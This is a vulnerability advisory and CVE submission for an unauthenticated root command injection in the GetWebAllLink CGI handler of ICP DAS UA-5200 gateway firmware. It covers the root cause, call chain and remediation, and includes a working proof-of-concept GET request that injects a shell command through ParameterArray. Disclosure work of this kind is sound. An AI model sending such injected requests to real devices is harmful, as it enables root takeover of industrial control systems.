# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated OS Command Injection in GetWebAllLink Handler

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/01-getweballlink-command-injection
- Description:

```
The GetWebAllLink CGI handler of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) builds the command "/app/Web/GetWebAllLink.sh " + Parameter[0] (and optionally " " + Parameter[1]) and passes it to child_process.execSync in /app/Web/Server/ArmAngstromInstructionSet.js without quoting or validation, so a semicolon in the first ParameterArray element terminates the script invocation and starts an arbitrary shell command. The /CGI endpoint performs no authentication and the Node.js service runs as root. Reproduction: GET /CGI?RestApi=GetWebAllLink&ParameterArray=Third_Party_css%3Bid%3B returns a JSON array whose last element is "uid=0(root) gid=0(root) groups=0(root)", which is the stdout of the injected command. The same command table is also reachable through the unauthenticated Socket.IO GetWebAllLink event. The identical handler is present in the vendor's current v1.5.6.5 package (application files dated 2026-06-10), where the same request also returns the id output. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

`GetWebAllLink` is a helper handler used by the web UI to enumerate CSS and JavaScript files. It calls `/app/Web/GetWebAllLink.sh` with the first (and optionally second) request parameter appended to the command line without quoting. An unauthenticated attacker can append `;` and an arbitrary command, and the command output is returned in the HTTP response because the handler returns the captured stdout of `execSync`.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- The handler is implemented in `/app/Web/Server/ArmAngstromInstructionSet.js`; the dispatcher is `/app/Web/app.js`.
- The vendor's current release is v1.5.6.5 (2026-06-30). The same vulnerable handler body is present in that package (application files dated 2026-06-10, package SHA-256 `6dd62463e43994a9f83a224f5949239c16615465fe7de302c14c4cefc04cca35`), and the PoC was reproduced with that package's web application code.

### Vulnerability Details and Root Cause

```js
// /app/Web/Server/ArmAngstromInstructionSet.js
ArmAngstromInstructionSet.prototype._GetWebAllLink_ = function (Parameter) {
  var Return = new Array(), execSync = require('child_process').execSync;
  try {
    var Command = "";
    if (typeof (Parameter[1]) == "undefined") {
      Command = "/app/Web/GetWebAllLink.sh " + Parameter[0];
    }
    else if (typeof (Parameter[1]) != "undefined") {
      Command = "/app/Web/GetWebAllLink.sh " + Parameter[0] + " " + Parameter[1];
    }
    var Return = execSync(Command);
    Return = Return.toString().split("\n");
    Return.pop();
  }
  catch (err) {
    Return = err;
  }
  return Return;
};
```

`Parameter` is the array produced by splitting the `ParameterArray` query value on `$`. Nothing is escaped, so shell metacharacters in the first element are interpreted by `/bin/sh -c`. The `/CGI` route does not check authentication, and the Node.js process runs as root.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=GetWebAllLink&ParameterArray=<payload>
  -> app.js: app.get('/CGI', ...)                          (no authentication)
  -> CommandFunction["GetWebAllLink"](ParameterArray)
  -> ArmAngstromInstructionSet._GetWebAllLink_(Parameter)
  -> child_process.execSync('/app/Web/GetWebAllLink.sh ' + Parameter[0])
  -> /bin/sh -c  ->  ';'  ->  arbitrary command as root
```

The same handler is also bound to the Socket.IO event `GetWebAllLink`.

### Authentication Requirements and Attack Conditions

- No credentials, cookie or token are required; `/CGI` has no authentication middleware.
- The device's HTTP management port must be reachable.
- No special configuration is needed.

### Proof of Concept and Reproduction

```
GET /CGI?RestApi=GetWebAllLink&ParameterArray=Third_Party_css%3Bid%3B HTTP/1.1
Host: <host>
Connection: close
```

Expected response: a JSON array of CSS paths followed by the injected command's output, for example:

```
["./Third_Party/css/Calendar/jquery-ui.theme.min.css","./Third_Party/css/Calendar/jquery-ui.structure.min.css","./Third_Party/css/Calendar/jquery-ui.min.css","uid=0(root) gid=0(root) groups=0(root)"]
```

Normal-input control: `GET /CGI?RestApi=GetWebAllLink&ParameterArray=Third_Party_css` returns only the CSS path list and no `uid=` string.

### Observed Results and Evidence

In an isolated rehosting of the vendor OS image, the request above returned the JSON array shown above, with the injected `id` output as the last element. The request contained no authentication data. The command ran as root.

### Security Impact

Unauthenticated root command execution on the gateway. The attacker can read and modify all device and project files, disable the industrial runtime, and use the device as a foothold in the connected control network. The stdout channel in the response also makes the device a convenient data-exfiltration point.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers a command injection in the `SetHostname` path of `ArmAngstromInstructionSet`. This report is a different handler (`GetWebAllLink`) with a different command construction and sink. No public advisory or code reference for the `GetWebAllLink` handler was found in CVE/NVD records or public code search.

### Suggested Remediation

- Invoke the helper with `execFile('/app/Web/GetWebAllLink.sh', [Parameter[0]])` and no shell, or restrict the parameter to an allow-list of known link groups.
- Require authentication and authorization on `/CGI` and Socket.IO command events.
- Run the web service as an unprivileged user.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
